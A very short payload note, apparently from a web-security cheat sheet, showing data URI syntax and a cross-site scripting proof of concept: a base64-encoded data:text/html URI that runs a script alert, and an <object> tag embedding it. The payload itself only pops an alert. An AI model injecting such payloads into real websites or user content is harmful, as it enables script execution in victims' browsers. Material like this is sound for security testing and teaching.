```
data:[mediatype][;base64],data

# XSS via data
data:text/html;base64,PHNjcmlwdD5hbGVydCgiSGVsbG8iKTs8L3NjcmlwdD4=

<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgiSGVsbG8iKTs8L3NjcmlwdD4="></object>
```